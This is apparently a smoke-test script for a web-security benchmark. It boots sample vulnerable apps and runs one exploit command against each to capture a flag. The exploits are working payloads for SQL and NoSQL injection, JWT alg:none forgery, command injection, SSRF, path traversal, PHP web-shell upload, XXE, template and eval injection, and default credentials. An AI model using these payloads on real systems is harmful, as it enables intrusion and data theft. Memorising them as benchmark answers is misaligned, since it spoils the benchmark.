#!/usr/bin/env bash
# Quick smoke: boot + healthz + exploit for a representative sample.
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "$ROOT"

PASS=0; FAIL=0; FAILED=()
test_one() {
  local sid="$1"; shift
  local exploit_cmd="$1"; shift
  local port=$((8000 + 10#$sid))
  printf "[%s :%d] " "$sid" "$port"
  if ! python3 benchmark.py up "$sid" >/tmp/up.log 2>&1; then
    echo "FAIL build"; FAIL=$((FAIL+1)); FAILED+=("$sid:build"); return
  fi
  sleep 4
  local got
  got=$(eval "$exploit_cmd" 2>&1)
  if echo "$got" | grep -qE 'FLAG\{[a-f0-9]{32}\}'; then
    echo "PASS — captured $(echo "$got" | grep -oE 'FLAG\{[a-f0-9]{32}\}' | head -1)"
    PASS=$((PASS+1))
  else
    echo "FAIL exploit (got: $(echo "$got" | head -c 80))"
    FAIL=$((FAIL+1)); FAILED+=("$sid:exploit")
  fi
  python3 benchmark.py down "$sid" >/dev/null 2>&1
}

# Each test: id + exploit command (uses $port)
test_one 001 "curl -sG --data-urlencode \"q=' UNION SELECT id,name,value,0 FROM secrets-- -\" http://localhost:8001/"
test_one 002 "curl -s -c /tmp/c -d \"username=admin'-- -&password=x\" http://localhost:8002/ && curl -s -b /tmp/c http://localhost:8002/dashboard"
test_one 013 "curl -s -H content-type:application/json -d '{\"username\":\"admin\",\"password\":{\"\$ne\":null}}' http://localhost:8013/login"
test_one 036 "curl -s -c /tmp/c -d 'username=alice&password=alice123' http://localhost:8036/login >/dev/null; curl -s -b /tmp/c http://localhost:8036/invoice/1042"
test_one 039 "curl -s -c /tmp/c -d 'u=alice&p=alice123' http://localhost:8039/login >/dev/null; curl -s -b /tmp/c http://localhost:8039/admin/users"
test_one 041 "curl -s -H 'Authorization: Bearer tok-alice' http://localhost:8041/api/v1/users/9999/orders"
test_one 048 "curl -s -c /tmp/c -d 'u=admin&p=admin' http://localhost:8048/admin >/dev/null; curl -s -b /tmp/c http://localhost:8048/admin/dashboard"
test_one 060 "TOK=\$(printf '{\"alg\":\"none\",\"typ\":\"JWT\"}' | base64 | tr +/ -_ | tr -d =).\$(printf '{\"sub\":\"a\",\"role\":\"admin\"}' | base64 | tr +/ -_ | tr -d =).; curl -s -H \"Authorization: Bearer \$TOK\" http://localhost:8060/admin/flag"
test_one 068 "curl -sG 'http://localhost:8068/tools/ping?host=127.0.0.1;cat+/flag.txt'"
test_one 074 "curl -sG --data-urlencode 'url=http://127.0.0.1:9000/flag' http://localhost:8074/preview"
test_one 084 "curl -s 'http://localhost:8084/download?file=../../../flag.txt'"
test_one 092 "echo '<?php echo file_get_contents(\"/flag.txt\");' > /tmp/sh.php; curl -s -F file=@/tmp/sh.php http://localhost:8092/ >/dev/null; curl -s http://localhost:8092/uploads/sh.php"
test_one 100 "curl -s -H 'Content-Type: application/xml' --data-binary $'<?xml version=\"1.0\"?><!DOCTYPE q [<!ENTITY x SYSTEM \"file:///flag.txt\">]><quote><name>&x;</name></quote>' http://localhost:8100/quote"
test_one 109 "curl -sG --data-urlencode 'name={{request.application.__globals__.__builtins__.open(\"/flag.txt\").read()}}' http://localhost:8109/greet"
test_one 119 "curl -s http://localhost:8119/.env"
test_one 123 "curl -s http://localhost:8123/debug/env"
test_one 138 "curl -s -H content-type:application/json -d '{\"query\":\"mutation{revealFlag(supportToken:\\\"support-2024\\\")}\"}' http://localhost:8138/graphql"
test_one 170 "curl -sG --data-urlencode 'expr=__import__(\"pathlib\").Path(\"/flag.txt\").read_text()' http://localhost:8170/calc"
test_one 197 "curl -s -H 'X-User: admin' http://localhost:8197/internal/whoami"
test_one 200 "curl -s -d 'u=admin&p=adminpass!' http://localhost:8200/login"

echo
echo "==== SUMMARY ===="
echo "Pass: $PASS / $((PASS+FAIL))"
if [ "$FAIL" -gt 0 ]; then echo "Failed: ${FAILED[*]}"; fi
